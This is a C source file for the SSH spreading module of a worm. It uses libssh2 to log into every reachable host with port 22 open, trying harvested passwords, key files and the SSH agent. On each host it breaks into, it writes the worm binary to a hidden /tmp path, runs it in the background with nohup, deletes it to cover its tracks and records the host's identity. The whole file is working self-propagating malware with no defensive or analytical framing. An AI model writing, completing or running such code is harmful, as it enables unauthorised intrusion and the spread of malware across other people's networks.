// spread_ssh.c — phase 2
// libssh2-based SSH spreader.
// For each host with :22 open:
//   1. try each harvest cred
//   2. on success: scp worm ELF to /tmp/.w
//   3. chmod +x, nohup, exec, rm
//   4. mark host in de-dup table

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <libssh2.h>

#include "../config.h"

// expose harvest creds
typedef struct {
    char user[64];
    char pass[128];
    char key_path[256];
} cred_t;
const cred_t *harvest_creds(size_t *n);
const char *harvest_user(size_t i);
const char *harvest_pass(size_t i);
const char *harvest_key(size_t i);

// accessors to discovered host list
typedef struct {
    char ip[INET_ADDRSTRLEN];
    uint8_t mac[6];
    int arp_live;
    int ssh_open;
} host_t;
const host_t *discover_hosts(size_t *n);

// de-dup
static uint64_t g_spread_seen[SPREAD_DEDUP_MAX];
static size_t g_spread_n = 0;
static pthread_mutex_t g_lock = PTHREAD_MUTEX_INITIALIZER;

static int already_spread(const char *ip) {
    uint64_t h = 1469598103934665603ULL;
    for (const char *s = ip; *s; s++) { h ^= (uint8_t)*s; h *= 1099511628211ULL; }
    pthread_mutex_lock(&g_lock);
    for (size_t i = 0; i < g_spread_n; i++)
        if (g_spread_seen[i] == h) { pthread_mutex_unlock(&g_lock); return 1; }
    if (g_spread_n < SPREAD_DEDUP_MAX) g_spread_seen[g_spread_n++] = h;
    pthread_mutex_unlock(&g_lock);
    return 0;
}

// ---------- libssh2 session ----------
typedef struct {
    int sock;
    LIBSSH2_SESSION *session;
    LIBSSH2_CHANNEL *channel;
} ssh_conn_t;

static int ssh_connect(ssh_conn_t *c, const char *ip) {
    c->sock = socket(AF_INET, SOCK_STREAM, 0);
    if (c->sock < 0) return -1;

    struct sockaddr_in sa = {0};
    sa.sin_family = AF_INET;
    sa.sin_port = htons(SSH_PORT);
    inet_pton(AF_INET, ip, &sa.sin_addr);

    if (connect(c->sock, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        close(c->sock); return -1;
    }

    c->session = libssh2_session_init();
    if (!c->session) { close(c->sock); return -1; }
    libssh2_session_set_blocking(c->session, 1);

    if (libssh2_session_handshake(c->session, c->sock) != 0) {
        libssh2_session_free(c->session); close(c->sock); return -1;
    }
    return 0;
}

static int ssh_auth_pass(ssh_conn_t *c, const char *user, const char *pass) {
    return libssh2_userauth_password(c->session, user, pass) == 0 ? 0 : -1;
}

static int ssh_auth_key(ssh_conn_t *c, const char *user, const char *key_path) {
    if (strcmp(key_path, "agent") == 0)
        return libssh2_userauth_publickey_fromfile(c->session, user, NULL, NULL, NULL) == 0 ? 0 : -1;
    return libssh2_userauth_publickey_fromfile(c->session, user, NULL, key_path, NULL) == 0 ? 0 : -1;
}

static int ssh_exec(ssh_conn_t *c, const char *cmd, char *out, size_t out_sz) {
    c->channel = libssh2_channel_open_session(c->session);
    if (!c->channel) return -1;
    if (libssh2_channel_exec(c->channel, cmd) != 0) return -1;

    size_t got = 0;
    if (out && out_sz > 0) {
        ssize_t r;
        while ((r = libssh2_channel_read(c->channel, out + got, out_sz - got - 1)) > 0)
            got += (size_t)r;
        out[got] = 0;
    }
    int rc = libssh2_channel_get_exit_status(c->channel);
    libssh2_channel_close(c->channel);
    libssh2_channel_free(c->channel);
    c->channel = NULL;
    return rc;
}

static int scp_upload(ssh_conn_t *c, const char *local_path, const char *remote_path) {
    FILE *f = fopen(local_path, "rb");
    if (!f) return -1;
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    fseek(f, 0, SEEK_SET);

    char cmd[512];
    snprintf(cmd, sizeof(cmd), "cat > %s", remote_path);

    c->channel = libssh2_channel_open_session(c->session);
    if (!c->channel) { fclose(f); return -1; }
    if (libssh2_channel_exec(c->channel, cmd) != 0) { fclose(f); return -1; }

    char buf[4096];
    size_t n;
    while ((n = fread(buf, 1, sizeof(buf), f)) > 0) {
        size_t off = 0;
        while (off < n) {
            ssize_t w = libssh2_channel_write(c->channel, buf + off, n - off);
            if (w <= 0) { fclose(f); return -1; }
            off += (size_t)w;
        }
    }
    libssh2_channel_send_eof(c->channel);
    libssh2_channel_wait_eof(c->channel);
    libssh2_channel_close(c->channel);
    libssh2_channel_free(c->channel);
    c->channel = NULL;
    fclose(f);
    (void)sz;
    return 0;
}

static int try_spread_host(const char *ip, const char *bin_path) {
    if (already_spread(ip)) { printf("[spread] skip %s (seen)\n", ip); return 0; }

    size_t n_creds;
    const cred_t *creds = harvest_creds(&n_creds);

    for (size_t i = 0; i < n_creds; i++) {
        ssh_conn_t c = {0};
        if (ssh_connect(&c, ip) != 0) { printf("[spread] %s connect fail\n", ip); return -1; }

        int auth_ok = -1;
        const char *user = harvest_user(i);
        const char *pass = harvest_pass(i);
        const char *key  = harvest_key(i);

        if (key && key[0]) auth_ok = ssh_auth_key(&c, user, key);
        else if (pass && pass[0]) auth_ok = ssh_auth_pass(&c, user, pass);

        if (auth_ok != 0) {
            libssh2_session_disconnect(c.session, "bye");
            libssh2_session_free(c.session);
            close(c.sock);
            continue;
        }

        printf("[spread] %s auth ok (user=%s)\n", ip, user);

        // 1. upload
        if (scp_upload(&c, bin_path, WORM_PATH) != 0) {
            printf("[spread] %s upload fail\n", ip);
            goto out;
        }

        // 2. chmod + exec + rm
        char cmd[512];
        snprintf(cmd, sizeof(cmd),
                 "chmod +x %s && nohup %s >/dev/null 2>&1 & sleep 1; rm -f %s",
                 WORM_PATH, WORM_PATH, WORM_PATH);
        ssh_exec(&c, cmd, NULL, 0);
        printf("[spread] %s exec ok\n", ip);

        // 3. print proof
        char out[256];
        if (ssh_exec(&c, "hostname; id -un", out, sizeof(out)) == 0)
            printf("[spread] %s fingerprint: %s\n", ip, out);

    out:
        libssh2_session_disconnect(c.session, "bye");
        libssh2_session_free(c.session);
        close(c.sock);
        return 0;
    }

    printf("[spread] %s no cred worked\n", ip);
    return -1;
}

int spread_ssh_run(const char *bin_path) {
    libssh2_init(0);

    size_t h_n;
    const host_t *hosts = discover_hosts(&h_n);
    printf("[spread] targets=%zu\n", h_n);

    for (size_t i = 0; i < h_n; i++) {
        if (hosts[i].ssh_open != 1) continue;
        try_spread_host(hosts[i].ip, bin_path);
    }

    libssh2_exit();
    return 0;
}